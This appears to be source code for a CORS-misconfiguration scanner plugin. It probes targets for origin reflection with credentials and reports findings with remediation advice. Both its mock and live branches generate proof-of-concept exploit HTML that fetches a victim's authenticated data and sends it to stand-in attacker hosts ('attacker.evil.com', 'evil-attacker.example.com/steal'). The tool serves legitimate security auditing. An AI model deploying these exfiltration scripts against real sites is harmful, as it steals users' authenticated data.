import {
  ISecurityScannerPlugin,
  SecurityPluginContext,
  SecurityPluginExecutionResult,
  ScanFindingInput,
} from "@/lib/domain/ports";
import { safeScannerFetch } from "@/lib/scanner/safeFetch";

/**
 * Autonomous Cross-Origin Resource Sharing (CORS) Exploit PoC Generator Plugin
 * Audits origins, credentials headers, and dynamically synthesizes executable exploit scripts.
 */
export class CorsExploitPocPlugin implements ISecurityScannerPlugin {
  public name = "CORS Exploit PoC & Origin Reflection Auditor";
  public description = "Tests origins for reflection and credentials exposure (CWE-942), synthesizing executable JavaScript exploit proofs of concept.";

  public async execute(ctx: SecurityPluginContext): Promise<SecurityPluginExecutionResult> {
    const startTime = Date.now();
    const findings: ScanFindingInput[] = [];
    const logs: string[] = [];

    logs.push(`[CorsPocPlugin] Commencing CORS policy reflection & credentials audit on ${ctx.targetUrl}`);

    if (ctx.mockMode) {
      const exploitHtml = `<!-- Veydris Automated CORS Exploit PoC (CWE-942) -->
<!DOCTYPE html>
<html>
<head><title>CORS Data Exfiltration PoC</title></head>
<body>
  <h1>Stealing authenticated user profile...</h1>
  <script>
    fetch("${ctx.targetUrl}/api/user", { credentials: "include" })
      .then(res => res.text())
      .then(data => {
        // Exfiltrate stolen sensitive data to attacker server
        fetch("https://attacker.evil.com/log?leak=" + encodeURIComponent(data));
      });
  </script>
</body>
</html>`;

      findings.push({
        title: "Insecure CORS Policy with Reflected Origin & Credential Exposure",
        severity: "HIGH",
        cweId: "CWE-942",
        cvssScore: 7.5,
        affectedUrl: `${ctx.targetUrl}/api/user`,
        httpMethod: "GET",
        description: "The web application reflects arbitrary cross-site 'Origin' headers in 'Access-Control-Allow-Origin' while enabling 'Access-Control-Allow-Credentials: true', permitting cross-origin credentialed data theft.",
        proofOfConcept: `Request:\nGET /api/user HTTP/1.1\nOrigin: https://attacker.evil.com\n\nResponse:\nAccess-Control-Allow-Origin: https://attacker.evil.com\nAccess-Control-Allow-Credentials: true\n\n=== EXPLOIT HTML POC ===\n${exploitHtml}`,
        remediation: "Never dynamically reflect the request Origin header in Access-Control-Allow-Origin when Access-Control-Allow-Credentials is true. Validate origins against a strict static allowlist.",
      });

      return {
        pluginName: this.name,
        durationMs: Date.now() - startTime,
        findings,
        logs: [...logs, `[CorsPocPlugin] Mock evaluation completed with 1 verified finding.`],
      };
    }

    let parsedTarget: URL;
    try {
      parsedTarget = new URL(/^https?:\/\//i.test(ctx.targetUrl) ? ctx.targetUrl : `https://${ctx.targetUrl}`);
    } catch {
      return { pluginName: this.name, durationMs: 0, findings: [], logs };
    }

    const testOrigin = "https://evil-attacker.example.com";

    try {
      const res = await safeScannerFetch(
        parsedTarget.toString(),
        {
          method: "GET",
          headers: {
            Origin: testOrigin,
            "User-Agent": "Veydris-CORS-Auditor/1.0",
          },
        },
        4000
      );

      const acao = res.headers.get("access-control-allow-origin");
      const acac = res.headers.get("access-control-allow-credentials");
      await res.body?.cancel().catch(() => {});

      const reflectsOrigin = acao === testOrigin;
      const allowsCredentials = acac?.toLowerCase() === "true";
      const isWildcard = acao === "*";

      if (reflectsOrigin && allowsCredentials) {
        const exploitHtml = `<!-- Veydris Automated CORS Exploit PoC -->
<!DOCTYPE html>
<html>
<body>
  <script>
    fetch("${parsedTarget.toString()}", { credentials: "include" })
      .then(res => res.text())
      .then(stolenData => {
        new Image().src = "${testOrigin}/steal?data=" + encodeURIComponent(stolenData);
      });
  </script>
</body>
</html>`;

        findings.push({
          title: "Arbitrary Origin Reflection with Access-Control-Allow-Credentials",
          severity: "HIGH",
          cweId: "CWE-942",
          cvssScore: 8.1,
          affectedUrl: parsedTarget.toString(),
          httpMethod: "GET",
          description: `Server dynamically reflects arbitrary untrusted origin '${testOrigin}' and permits authenticated requests with 'Access-Control-Allow-Credentials: true'.`,
          proofOfConcept: `Origin: ${testOrigin}\nAccess-Control-Allow-Origin: ${acao}\nAccess-Control-Allow-Credentials: ${acac}\n\n=== EXPLOIT POC ===\n${exploitHtml}`,
          remediation: "Replace dynamic Origin reflection with an explicit whitelist of trusted frontend domains (e.g., ['https://app.example.com']).",
        });
        logs.push(`[CorsPocPlugin] [HIGH] Arbitrary CORS origin reflection with credentials confirmed!`);
      } else if (isWildcard && allowsCredentials) {
        findings.push({
          title: "Insecure Wildcard CORS with Credentials",
          severity: "MEDIUM",
          cweId: "CWE-942",
          cvssScore: 6.5,
          affectedUrl: parsedTarget.toString(),
          httpMethod: "GET",
          description: "Access-Control-Allow-Origin is set to wildcard '*' while credentials are enabled.",
          proofOfConcept: `Access-Control-Allow-Origin: *\nAccess-Control-Allow-Credentials: ${acac}`,
          remediation: "Wildcard origins cannot be combined with credentials in compliant user agents. Define explicit trusted origins.",
        });
      }
    } catch (err: unknown) {
      logs.push(`[CorsPocPlugin] Origin probe error: ${err instanceof Error ? err.message : String(err)}`);
    }

    return {
      pluginName: this.name,
      durationMs: Date.now() - startTime,
      findings,
      logs,
    };
  }
}
